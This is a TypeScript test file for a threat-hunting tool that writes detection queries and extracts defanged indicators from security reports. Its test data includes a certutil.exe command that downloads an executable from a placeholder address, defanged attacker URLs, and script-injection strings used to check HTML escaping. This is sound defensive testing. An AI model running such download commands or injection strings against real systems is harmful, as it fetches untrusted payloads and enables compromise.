import assert from 'node:assert/strict'
import { test } from 'node:test'
import { parseAllDocuments } from 'yaml'
import { byTable, huntFor, processesOf, write, writeSigns, type Field, type Hunted } from '../src/engine/hunt.ts'
import type { Artifact } from '../src/engine/types.ts'
import { mergeSigns, defang, refang, signsIn, type Sighting } from '../src/pipeline/signs.ts'
import { connect, huntCard, signsPage } from '../src/site/dossier.ts'
import { provesItself } from '../src/site/hunts.ts'
import { techniquesNow } from '../src/site/now.ts'

const command = (raw: string, program: string, platform: Artifact['platform'] = 'windows'): Artifact => ({ kind: 'command', raw, program, platform }) as Artifact
const EMPTY: Field = { normal: [], attacks: [] }
const ABOUT = { title: "It's a \"test\" */ ```", url: 'https://example.net/a', source: 'A', date: '2026-12-28' }
const sighting = (change: Partial<Sighting>): Sighting => ({ id: 'a', url: 'https://example.net/a', source: 'a', sourceName: 'A', title: 'A', published: '2026-12-28', cves: [], techniques: [], signs: {}, ...change })

test('a hunt keeps what stays the same, and finds its own command', () => {
  const artifact = command('certutil.exe -urlcache -split -f http://203.0.113.9/a.exe C:\\Users\\Public\\a.exe', 'certutil.exe')
  const hunt = huntFor(artifact, 'x', EMPTY)!
  assert.equal(hunt.program, 'certutil.exe')
  assert.ok(!hunt.all.some(piece => piece.includes('203.0.113.9')), 'an address changes')
  assert.ok(provesItself(hunt, artifact))
  assert.ok(!provesItself(hunt, command('certutil.exe -hashfile a.txt', 'certutil.exe')))
})

test('a hunt that would find much normal work is not written', () => {
  const artifact = command('certutil.exe -urlcache -split -f http://203.0.113.9/a.exe a.exe', 'certutil.exe')
  const same = processesOf(artifact)
  assert.equal(huntFor(artifact, 'x', { normal: Array.from({ length: 5 }, () => same[0]!), attacks: [] }), null)
  assert.equal(huntFor(artifact, 'x', { normal: [same[0]!], attacks: [] })!.normal, 1)
  assert.equal(huntFor(command('tar -xf a.tar', 'tar', 'linux'), 'x', EMPTY)?.normal, undefined, 'there is no normal sample for Linux')
})

test('every language escapes what a report can contain', () => {
  const clause = { kind: 'process', platform: 'windows', program: 'a.exe', all: ['c:\\x\\"y*?', "it's"] } as const
  const list = [{ ...clause, all: [...clause.all] }]
  assert.match(write('kql', list, ABOUT), /contains @"c:\\x\\""y\*\?"/)
  assert.match(write('spl', list, ABOUT), /\*c:\\\\x\\\\\\"y/)
  assert.match(write('esql', list, ABOUT), /"""\*c:\\\\x\\\\"y\\\*\\\?\*"""/)
  const [document] = parseAllDocuments(write('sigma', list, ABOUT))
  assert.equal(document!.errors.length, 0)
  assert.deepEqual((document!.toJS() as { detection: { selection: Record<string, unknown> } }).detection.selection['CommandLine|contains|all'], ['c:\\x\\"y\\*\\?', "it's"])
  // A Splunk search starts with its command, and the title cannot end the comment.
  assert.match(write('spl', list, ABOUT), /^\| tstats/)
  assert.equal(write('spl', list, ABOUT).split('```').length, 5)
})

test('one query per log, and the same clause once', () => {
  const a = { kind: 'process', platform: 'windows', program: 'a.exe', all: ['one', 'two'] } as const
  const groups = byTable([{ ...a, all: ['one', 'two'] }, { ...a, all: ['two', 'one'] }, { kind: 'registry', platform: 'windows', all: ['software\\x'] }])
  assert.deepEqual(groups.map(group => group.length), [1, 1])
})

test('only what the publisher marked as hostile is an address', () => {
  const found = signsIn('See https://vendor.example.org/help and github[.]com. The implant calls hxxps://cdn[.]bad-place[.]net/u.php and 198[.]18[.]0[.]7, then 10[.]0[.]0[.]1. It drops setup[.]exe. Mail from a@evil-mail[.]com.')
  assert.deepEqual(found.ip, ['198[.]18[.]0[.]7'])
  assert.deepEqual(found.domain, ['cdn[.]bad-place[.]net'])
  assert.deepEqual(found.url, ['hxxps://cdn[.]bad-place[.]net/u.php'])
})

test('a hash counts when it is one, and the hash of nothing does not', () => {
  const sha = 'a1b2c3d4'.repeat(8)
  assert.deepEqual(signsIn(`SHA256 ${sha.toUpperCase()} and e3b0c44298fc1c149afbf4c8996fb92427ae41e4649b934ca495991b7852b855`), { sha256: [sha] })
  assert.deepEqual(signsIn(`commit ${'a1b2c3d4'.repeat(5)}`), {}, 'forty characters are also a commit')
})

test('defang and refang undo each other', () => {
  for (const value of ['203.0.113.7', 'bad-place.net', 'https://bad-place.net:8080/a.b?c=d']) assert.equal(refang(defang(value)), value)
})

test('old addresses are dropped, and a report read again replaces itself', () => {
  const list = mergeSigns([sighting({ title: 'old' }), sighting({ url: 'https://example.net/b', published: '2026-01-01' })], [sighting({ title: 'new' })], '2026-12-28')
  assert.deepEqual(list.map(item => item.title), ['new'])
})

test('a query for addresses names each kind in its own field', () => {
  const signs = { ip: ['203.0.113.7'], domain: ['bad-place.net'], sha256: ['a'.repeat(64)] }
  assert.match(writeSigns('kql', signs, ABOUT), /RemoteIP in \(addresses\) or RemoteUrl has_any \(names\)/)
  assert.match(writeSigns('spl', signs, ABOUT), /^\| tstats[\s\S]*\| append \[\| tstats/)
  assert.match(writeSigns('esql', signs, ABOUT), /destination\.ip: \("203\.0\.113\.7"\)/)
  for (const document of parseAllDocuments(writeSigns('sigma', signs, ABOUT))) assert.equal(document.errors.length, 0)
})

test('connected reports show what they share, and a shared service connects nothing', () => {
  const ip = ['203[.]0[.]113[.]7']
  const links = connect([sighting({ signs: { ip } }), sighting({ id: 'b', url: 'https://example.net/b', signs: { ip } }), sighting({ id: 'c', url: 'https://example.net/c' })])
  assert.deepEqual(links.get('a')!.map(link => [link.to.id, link.why]), [['b', ['Both name 203[.]0[.]113[.]7']]])
  assert.equal(links.has('c'), false)
  assert.equal(connect(Array.from({ length: 9 }, (_, i) => sighting({ id: String(i), url: `https://example.net/${i}`, signs: { ip } }))).size, 0)
})

test('a trend needs three reports and something to compare with', () => {
  const recent = Array.from({ length: 3 }, (_, i) => sighting({ id: `r${i}`, techniques: ['T1', 'T2'] }))
  const before = Array.from({ length: 4 }, (_, i) => sighting({ id: `b${i}`, published: '2026-11-10', techniques: ['T2'] }))
  const known = (): boolean => true
  assert.deepEqual(techniquesNow([...recent, ...before], '2026-12-28', known).rows.map(row => [row.id, row.trend]), [['T1', 'new'], ['T2', undefined]])
  assert.equal(techniquesNow(recent, '2026-12-28', known).rows[0]!.trend, undefined)
  assert.deepEqual(techniquesNow(recent.slice(1), '2026-12-28', known).rows, [])
})

test('text from a report cannot place markup in the hunt or the list', () => {
  const hunt: Hunted = { kind: 'process', platform: 'windows', program: 'a.exe', all: ['<img src=x>'], raw: '<img src=x>', others: 0, normal: 0 }
  const html = huntCard([hunt, { ...hunt, all: ['<script>'] }], { ...ABOUT, title: '</code><script>' }, 10) + signsPage([sighting({ title: '<script>', signs: { ip: ['1[.]2[.]3[.]4'] } })], '2026-12-28').body
  assert.ok(!/<script|<img/.test(html))
})
